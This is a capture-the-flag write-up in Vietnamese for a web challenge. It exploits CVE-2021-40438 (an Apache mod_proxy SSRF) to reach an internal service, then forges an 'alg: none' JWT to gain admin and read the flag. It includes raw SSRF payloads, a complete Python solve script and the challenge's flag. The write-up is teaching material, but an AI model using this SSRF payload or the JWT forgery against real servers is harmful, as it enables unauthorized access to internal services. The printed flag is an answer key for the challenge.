# None Shall Pass

**Author**: carax49<br>
**Date**: 2026-12-19

## Overview

- Category: Web Exploitation
- Flag format: AJCCBC{...}

## Summary

Gateway dùng **Apache HTTP Server 2.4.48** với `mod_proxy`, dính **CVE-2021-40438** (SSRF). Lỗi cho phép chuyển request tới service nội bộ trên loopback `127.0.0.1:8080`. Service nội bộ dùng JWT nhưng middleware chấp nhận `alg: "none"` với chữ ký rỗng, nên có thể tự forge token quyền `admin` để gọi `/api/admin/flag`.

## Solution

### Bước 1: Thu thập thông tin công khai

Truy cập `http://3.1.224.56:10060/robots.txt`:

```text
User-agent: *
Disallow: /admin
Disallow: /api/internal/
Disallow: /gateway-status.json
Disallow: /telemetry-schema.json

# Notice: Internal operations microservices relocated to loopback ports 8080-8090 during gateway migration.
# Direct external routing is prohibited. Microservice discovery available internally via /api/v1/discovery.
```

Truy cập `http://3.1.224.56:10060/gateway-status.json`:

```json
{
  "gateway": "Zenith-Edge-Gateway-v4",
  "status": "OPERATIONAL",
  "target_services": [
    {
      "name": "Public Landing Portal",
      "bind": "127.0.0.1:8000",
      "exposure": "PUBLIC"
    },
    {
      "name": "Internal Operations Microservice",
      "bind": "127.0.0.1:8080",
      "exposure": "INTERNAL_ONLY",
      "auth": "JWT Bearer Token"
    }
  ]
}
```

Response 404 của server lộ header/body:

```text
Apache/2.4.48 (Unix)
```

Đây là phiên bản ảnh hưởng bởi **CVE-2021-40438** — SSRF trong `mod_proxy` của Apache.

### Bước 2: Khai thác CVE-2021-40438 để gọi service nội bộ

Payload SSRF dùng tiền tố `unix:` kèm chuỗi `A` dài và dấu `|`, theo sau là URL đích:

```http
GET /x?unix:AAAA...A|http://127.0.0.1:8080/api/v1/discovery HTTP/1.1
Host: 3.1.224.56:10060
Connection: close
```

Chuỗi `A` dài khoảng 5000 ký tự làm `ap_runtime_dir_relative()` lỗi, khiến `uds_path` thành `NULL`; Apache dùng URL phía sau `|` làm đích proxy.

Gọi `/api/v1/discovery` qua SSRF sẽ nhận được danh sách endpoint nội bộ:

```json
{
  "service": "Zenith-Internal-Mesh",
  "endpoints": [
    {"path": "/api/register", "method": "POST", "auth": "NONE"},
    {"path": "/api/login", "method": "POST", "auth": "NONE"},
    {"path": "/api/user/profile", "method": "GET", "auth": "BEARER"},
    {"path": "/api/admin/users", "method": "GET", "auth": "BEARER (admin)"},
    {"path": "/api/admin/config", "method": "GET", "auth": "BEARER (admin)"},
    {"path": "/api/admin/flag", "method": "GET", "auth": "BEARER (admin)"}
  ]
}
```

### Bước 3: Forge JWT với `alg: none`

JWT bình thường lấy từ `/api/login` có dạng:

```json
Header:  {"typ":"JWT","alg":"HS256"}
Payload: {"sub":"operator","role":"operator","iss":"zenith-internal-auth",...}
```

Middleware kiểm tra JWT quá lỏng, chấp nhận header:

```json
{"typ":"JWT","alg":"none"}
```

với phần signature rỗng. Ta tự tạo token với payload quyền admin:

```json
{
  "sub": "admin",
  "role": "admin",
  "iss": "zenith-internal-auth"
}
```

Token có dạng:

```text
<base64url(header)>.<base64url(payload)>.
```

Sau đó gửi kèm header `Authorization: Bearer <token>` qua SSRF tới `/api/admin/flag`.

### Script solve

```python
#!/usr/bin/env python3
import base64
import json
import socket
import time

HOST = "3.1.224.56"
PORT = 10060


def b64url(data: dict) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def forge_admin_jwt() -> str:
    now = int(time.time())
    header = {"typ": "JWT", "alg": "none"}
    payload = {
        "sub": "admin",
        "role": "admin",
        "iss": "zenith-internal-auth",
        "iat": now,
        "exp": now + 3600,
    }
    return f"{b64url(header)}.{b64url(payload)}."


def ssrf_get(target: str, token: str) -> bytes:
    # CVE-2021-40438: unix: + long path + | + URL đích
    path = "/x?unix:" + ("A" * 5000) + "|" + target

    request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {HOST}:{PORT}\r\n"
        f"Authorization: Bearer {token}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()

    sock = socket.create_connection((HOST, PORT), timeout=15)
    sock.sendall(request)
    sock.settimeout(15)

    data = b""
    while True:
        try:
            chunk = sock.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    sock.close()
    return data


def main():
    token = forge_admin_jwt()
    target = "http://127.0.0.1:8080/api/admin/flag"
    raw = ssrf_get(target, token)

    body = raw.split(b"\r\n\r\n", 1)[1]
    result = json.loads(body)
    print(result["flag"])


if __name__ == "__main__":
    main()
```

Chạy script:

```bash
python3 solve.py
```

Output:

```text
AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}
```

## Flag

```text
AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}
```
